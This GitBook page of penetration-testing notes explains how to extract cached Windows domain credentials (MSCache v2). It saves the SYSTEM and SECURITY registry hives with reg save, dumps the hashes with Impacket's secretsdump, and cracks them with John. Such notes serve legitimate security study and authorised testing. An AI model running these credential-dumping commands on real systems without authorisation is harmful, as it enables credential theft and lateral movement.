---
description: >-
  Active Directory security notes for Extracting MSCache from registry hives, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Extracting MSCache from registry hives

### Save the necessary hives

From Windows:

```bash
reg save hklm\system system.save
```

Puis :

```bash
reg save hklm\security security.save
```

We then transfer the files to Linux.

### Extraction with Impacket

On Linux:

```bash
secretsdump.py -system system.save -security security.save LOCAL
```

This command extracts MSCache information into a usable format.

<figure><img src="../../.gitbook/assets/image (3307).png" alt=""><figcaption></figcaption></figure>

### Crack with John

To crack an MSCache v2 hash with John:

```bash
john --format=mscash2 hash
```

<figure><img src="../../.gitbook/assets/image (3308).png" alt=""><figcaption></figcaption></figure>
